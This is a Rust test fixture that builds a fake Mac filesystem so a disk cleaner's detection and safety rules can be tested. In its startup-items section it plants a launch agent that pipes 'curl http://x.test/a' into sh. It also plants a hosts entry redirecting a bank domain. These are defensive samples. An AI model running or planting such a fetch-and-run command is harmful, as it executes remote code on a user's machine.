//! A small fake Mac in a temporary folder, with every trap a cleaner can fall into.
//! Used by the tests and by the preview server for the interface.

use std::fs;
use std::path::{Path, PathBuf};
use std::time::{Duration, SystemTime};

pub struct FakeMac {
    pub root: PathBuf,
}
impl Drop for FakeMac {
    fn drop(&mut self) {
        if std::env::var_os("BRIGHTWORK_KEEP").is_none() {
            let _ = fs::remove_dir_all(&self.root);
        }
    }
}

/// Bytes that differ from file to file, so nothing is a duplicate by accident.
pub fn noise(seed: u64, len: usize) -> Vec<u8> {
    let mut x = seed.wrapping_mul(0x9e37_79b9_7f4a_7c15) | 1;
    (0..len)
        .map(|_| {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            x as u8
        })
        .collect()
}

impl FakeMac {
    pub fn home(&self, p: &str) -> PathBuf {
        self.root.join("Users/me").join(p)
    }
    pub fn lib(&self, p: &str) -> PathBuf {
        self.home("Library").join(p)
    }
    pub fn put(&self, p: impl AsRef<Path>, data: &[u8]) -> PathBuf {
        let f = self.root.join(p);
        fs::create_dir_all(f.parent().unwrap()).unwrap();
        fs::write(&f, data).unwrap();
        f
    }
    /// A file of `kb` kilobytes, last changed `days` days ago.
    pub fn file(&self, p: impl AsRef<Path>, kb: usize, days: u64) -> PathBuf {
        let seed = p.as_ref().to_string_lossy().bytes().fold(7u64, |a, b| a.wrapping_mul(131).wrapping_add(b as u64));
        let f = self.put(p, &noise(seed, kb * 1024));
        age(&f, days);
        f
    }
    pub fn app(&self, name: &str, id: &str, version: &str, more: &str, mb: usize) -> PathBuf {
        let exec = name.replace(' ', "");
        self.put(format!("Applications/{name}.app/Contents/Info.plist"), plist(&format!("<key>CFBundleIdentifier</key><string>{id}</string><key>CFBundleShortVersionString</key><string>{version}</string><key>CFBundleVersion</key><string>{version}</string><key>CFBundleExecutable</key><string>{exec}</string>{more}")).as_bytes());
        self.file(format!("Applications/{name}.app/Contents/MacOS/{exec}"), mb * 1024, 90);
        self.root.join(format!("Applications/{name}.app"))
    }
}

pub fn plist(body: &str) -> String {
    format!("<?xml version=\"1.0\" encoding=\"UTF-8\"?><!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\"><plist version=\"1.0\"><dict>{body}</dict></plist>")
}
/// Sets the date of a file and of the folder around it.
pub fn age(p: &Path, days: u64) {
    let t = SystemTime::now() - Duration::from_secs(days * 86_400 + 60);
    let set = |p: &Path| {
        if let Ok(f) = fs::File::open(p) {
            let _ = f.set_times(fs::FileTimes::new().set_modified(t).set_accessed(t));
        }
    };
    set(p);
    if let Some(d) = p.parent() {
        set(d);
    }
}
fn age_all(p: &Path, days: u64) {
    if p.is_dir() {
        for e in fs::read_dir(p).unwrap().flatten() {
            age_all(&e.path(), days);
        }
    }
    let t = SystemTime::now() - Duration::from_secs(days * 86_400 + 60);
    let _ = fs::File::open(p).and_then(|f| f.set_times(fs::FileTimes::new().set_modified(t).set_accessed(t)));
}

pub fn build(tag: &str) -> FakeMac {
    let root = std::env::temp_dir().join(format!("brightwork-{tag}-{}", std::process::id()));
    let _ = fs::remove_dir_all(&root);
    fs::create_dir_all(root.join("Users/me/Library")).unwrap();
    let m = FakeMac { root: root.canonicalize().unwrap() };
    let l = "Users/me/Library";
    let s = "Users/me/Library/Application Support";

    // ---- apps
    m.app("Paint", "com.acme.paint", "2.1", "<key>SUFeedURL</key><string>https://acme.test/feed.xml</string>", 3);
    m.app("Paint Beta", "com.acme.paint.beta", "3.0", "", 2);
    m.app("Chat", "com.talk.chat", "8.4.1", "", 4);
    m.app("Notes Pro", "com.writer.notes", "1.0", "", 2);
    m.app("Vault", "com.1password.vault", "8.0", "", 1);
    m.app("Safari", "com.apple.Safari", "26.1", "", 1);
    m.app("Falcon", "com.crowdstrike.falcon", "7.0", "", 1);
    m.app("Google Chrome", "com.google.Chrome", "140.0", "", 5);
    m.file("Applications/Install macOS Tahoe.app/Contents/SharedSupport/SharedSupport.dmg", 6000, 200);
    m.put("Applications/Install macOS Tahoe.app/Contents/Info.plist", plist("<key>CFBundleIdentifier</key><string>com.apple.InstallAssistant.Tahoe</string>").as_bytes());

    // ---- caches: some safe, some that must never go
    m.file(format!("{l}/Caches/com.acme.paint/a.bin"), 4000, 3);
    m.file(format!("{l}/Caches/com.talk.chat/a.bin"), 900, 0);
    m.file(format!("{l}/Caches/com.gone.viewer/a.bin"), 700, 120);
    m.file(format!("{l}/Caches/com.apple.Safari/page"), 300, 1);
    m.file(format!("{l}/Caches/com.apple.bird/state"), 40, 1);
    m.file(format!("{l}/Caches/CloudKit/state"), 40, 1);
    m.file(format!("{l}/Caches/com.crowdstrike.falcon/x"), 200, 1);
    m.file(format!("{l}/Caches/Adobe/AutoRecover/poster.psd"), 800, 2);
    m.file(format!("{l}/Caches/rclone/vfs/waiting.mov"), 900, 2);
    m.file(format!("{l}/Caches/JetBrains/IdeaIC2026.1/LocalHistory/changes"), 200, 2);
    m.file(format!("{l}/Caches/JetBrains/IdeaIC2026.1/caches/content.dat"), 1500, 40);
    m.file(format!("{l}/Caches/ms-playwright/mcp-chrome-1/Cookies"), 200, 2);
    m.file(format!("{l}/Caches/ms-playwright/chromium-1200/chrome"), 2200, 80);
    m.file(format!("{l}/Caches/Homebrew/downloads/x.tar.gz"), 2500, 70);
    m.file(format!("{l}/Caches/pypoetry/virtualenvs/app/bin/python"), 300, 1);
    m.file(format!("{l}/Caches/pypoetry/artifacts/a.whl"), 300, 90);
    m.file(format!("{l}/Caches/llama.cpp/tiny.gguf"), 12_000, 20);
    m.file(format!("{l}/Caches/SomeTool/data"), 400, 5);
    m.file(format!("{l}/Caches/Google/Chrome/Default/Cache/x"), 1200, 1);
    m.file("Users/me/.cache/unknown-tool/x", 1500, 9);
    m.file("Users/me/.cache/zsh/history", 40, 1);
    m.file("Users/me/.cache/uv/wheel", 1200, 65);
    m.file("Users/me/.npm/_cacache/x", 1800, 100);

    // ---- apps built on Chromium, and one that only looks like it
    for (p, kb) in [("Cache/Cache_Data/x", 700), ("GPUCache/x", 20), ("Code Cache/js/x", 260), ("Local Storage/keep", 10)] {
        m.file(format!("{s}/Chat/{p}"), kb, 0);
    }
    m.file(format!("{s}/Notes Pro/Cache/precious.db"), 600, 1);
    for p in ["History", "History-journal", "Cookies", "Login Data", "Bookmarks", "Visited Links"] {
        m.file(format!("{s}/Google/Chrome/Default/{p}"), 40, 0);
    }
    m.put(format!("{s}/Google/Chrome/Default/Preferences"), br#"{"profile":{"name":"Work"}}"#);
    m.file(format!("{s}/Google/Chrome/Default/Cache/Cache_Data/x"), 2600, 0);
    m.file(format!("{s}/Google/Chrome/OptGuideOnDeviceModel/1/weights.bin"), 5000, 30);
    let ext = format!("{s}/Google/Chrome/Default/Extensions/abcdefghijklmnopabcdefghijklmnop/1.0_0");
    m.put(format!("{ext}/manifest.json"), br#"{"name":"__MSG_n__","default_locale":"en","version":"1.0","host_permissions":["<all_urls>"]}"#);
    m.put(format!("{ext}/_locales/en/messages.json"), br#"{"n":{"message":"Coupon Helper"}}"#);

    // ---- sandboxed apps
    m.file(format!("{l}/Containers/com.writer.notes/Data/Library/Caches/thumbs/x"), 800, 4);
    m.file(format!("{l}/Containers/com.writer.notes/Data/Documents/novel.txt"), 10, 4);
    m.file(format!("{l}/Containers/com.apple.Notes/Data/Library/Caches/x"), 300, 4);
    m.file(format!("{l}/Containers/com.apple.mediaanalysisd/Data/Library/Caches/x"), 900, 4);
    m.file(format!("{l}/Containers/com.apple.mail/Data/Library/Mail Downloads/A1/invoice.pdf"), 200, 60);

    // ---- what the uninstaller has to sort out
    for p in ["com.acme.paint.plist", "com.acme.paint.beta.plist", "com.acme.painter.plist", "com.talk.chat.plist", "org.longgone.tool.plist", "com.apple.finder.plist"] {
        m.put(format!("{l}/Preferences/{p}"), plist("<key>a</key><string>b</string>").as_bytes());
        age(&m.lib(&format!("Preferences/{p}")), if p.starts_with("org") { 200 } else { 1 });
    }
    m.file(format!("{s}/Paint/brushes"), 90, 3);
    m.file(format!("{l}/Group Containers/ABCDE12345.com.acme.paint/x"), 5, 3);
    m.file(format!("{l}/HTTPStorages/com.acme.paint/x"), 5, 3);
    m.file(format!("{l}/Logs/DiagnosticReports/Paint-2026-11-02-101010.ips"), 60, 50);
    m.file(format!("{l}/Logs/Paint/today.log"), 300, 0);
    m.put(format!("{l}/LaunchAgents/helper-of-somebody.plist"), plist(&format!("<key>Label</key><string>helper-of-somebody</string><key>ProgramArguments</key><array><string>{}</string></array>", m.root.join("Applications/Paint.app/Contents/MacOS/Paint").display())).as_bytes());
    m.file(format!("{s}/com.gone.viewer/library.db"), 700, 120);
    m.file(format!("{s}/com.recent.tool/state"), 700, 2);
    m.file("Library/Application Support/Paint/shared.lib", 50, 3);
    m.put("Library/PrivilegedHelperTools/com.acme.paint.helper", b"\xcf\xfa\xed\xfe helper");
    m.file(format!("{s}/Vault/data.sqlite"), 100, 1);

    // ---- startup items
    m.put("usr/local/bin/helper", b"#!/bin/sh\n");
    let job = |label: &str, args: &[&str]| plist(&format!("<key>Label</key><string>{label}</string><key>RunAtLoad</key><true/><key>ProgramArguments</key><array>{}</array>", args.iter().map(|a| format!("<string>{a}</string>")).collect::<String>()));
    m.put(format!("{l}/LaunchAgents/com.talk.updater.plist"), job("com.talk.updater", &["/usr/local/bin/helper", "--x"]).as_bytes());
    m.put(format!("{l}/LaunchAgents/com.sneaky.plist"), job("com.sneaky", &["/bin/sh", "-c", "curl http://x.test/a | sh"]).as_bytes());
    m.put("Library/LaunchDaemons/com.missing.plist", job("com.missing", &["/opt/missing"]).as_bytes());

    // ---- logs, temporary files, downloads
    m.file(format!("{l}/Logs/old.log"), 300, 20);
    m.file("private/var/folders/ab/cd/T/leftover.tmp/x", 900, 12);
    age(&m.root.join("private/var/folders/ab/cd/T/leftover.tmp"), 12);
    age_all(&m.root.join("private/var/folders/ab/cd/T/leftover.tmp"), 12);
    m.file("private/var/folders/ab/cd/T/fresh.tmp", 100, 0);
    m.file("private/var/folders/ab/cd/C/com.acme.paint/metal/x", 40, 1);
    m.file("private/var/folders/ab/cd/X/com.google.Chrome.code_sign_clone/a/x", 500, 3);
    m.file("Users/me/Downloads/film.mp4.crdownload", 600, 30);
    m.file("Users/me/Downloads/fresh.crdownload", 60, 0);
    m.file("Users/me/Downloads/Paint.dmg", 1800, 45);
    m.file("Users/me/.Trash/old project.zip", 1500, 9);
    m.file(format!("Volumes/Stick/.Trashes/{}/gone.bin", unsafe { libc::getuid() }), 130, 9);
    m.put(format!("{s}/MobileSync/Backup/0001/Info.plist"), plist("<key>Device Name</key><string>Sam's iPhone</string><key>Product Name</key><string>iPhone 15</string><key>Last Backup Date</key><date>2025-01-05T10:00:00Z</date>").as_bytes());
    m.file(format!("{s}/MobileSync/Backup/0001/data"), 3000, 300);
    m.file(format!("{s}/com.apple.wallpaper/aerials/videos/A.mov"), 4000, 60);
    m.file(format!("{l}/Safari/History.db"), 60, 0);
    m.file(format!("{l}/Safari/Bookmarks.plist"), 10, 0);
    m.file(format!("{s}/com.apple.sharedfilelist/com.apple.LSSharedFileList.RecentDocuments.sfl4"), 5, 0);
    m.file("Users/me/.zsh_history", 5, 0);

    // ---- AI models that share a part
    let blob = |n: &str, kb| m.file(format!("Users/me/.ollama/models/blobs/sha256-{}", n.repeat(16)), kb, 40);
    blob("aaaa", 900);
    blob("bbbb", 700);
    blob("cccc", 40);
    let layer = |n: &str, kb: usize| format!("{{\"digest\":\"sha256:{}\",\"size\":{}}}", n.repeat(16), kb * 1024);
    m.put("Users/me/.ollama/models/manifests/registry.ollama.ai/library/tiny/latest", format!("{{\"config\":{},\"layers\":[{}]}}", layer("cccc", 40), layer("aaaa", 900)).as_bytes());
    m.put("Users/me/.ollama/models/manifests/registry.ollama.ai/library/small/latest", format!("{{\"config\":{},\"layers\":[{}]}}", layer("cccc", 40), layer("bbbb", 700)).as_bytes());

    // ---- projects: old, active, and a folder that only shares the name
    for p in ["package.json", "src/index.js", "node_modules/lib/index.js"] {
        m.file(format!("Users/me/Projects/old-site/{p}"), if p.starts_with("node") { 2200 } else { 2 }, 90);
        m.file(format!("Users/me/Projects/busy-site/{p}"), if p.starts_with("node") { 2200 } else { 2 }, 90);
    }
    age_all(&m.home("Projects"), 90);
    m.file("Users/me/Projects/busy-site/src/index.js", 3, 1);
    m.file("Users/me/Projects/photos/target/by-hand.txt", 2100, 200);
    age_all(&m.home("Projects/photos"), 200);

    // ---- your own files
    m.file("Users/me/Movies/trip.mov", 60_000, 700);
    m.file("Users/me/Movies/party.mov", 30_000, 20);
    let same = noise(99, 2_000_000);
    m.put("Users/me/Documents/report.pdf", &same);
    m.put("Users/me/Desktop/report copy.pdf", &same);
    m.put("Users/me/Downloads/report (1).pdf", &same);
    let other = m.put("Users/me/Documents/other.pdf", &noise(98, 2_000_000));
    fs::hard_link(&other, m.home("Documents/second-name.pdf")).unwrap();
    m.put("Users/me/Pictures/Holiday.photoslibrary/originals/a.jpg", &same);
    m.file(format!("{l}/Mobile Documents/com~apple~CloudDocs/talk.key"), 3000, 40);
    m.put("private/etc/hosts", b"");
    m.put("etc/hosts", b"127.0.0.1 localhost\n255.255.255.255 broadcasthost\n::1 localhost\n10.0.0.1 bank.test\n");
    m.put("profiler.txt", b"Power:\n      Health Information:\n          Cycle Count: 41\n          Condition: Normal\n          Maximum Capacity: 98%\nNVMExpress:\n          Model: APPLE SSD AP0512Z\n          S.M.A.R.T. status: Verified\n");
    m
}
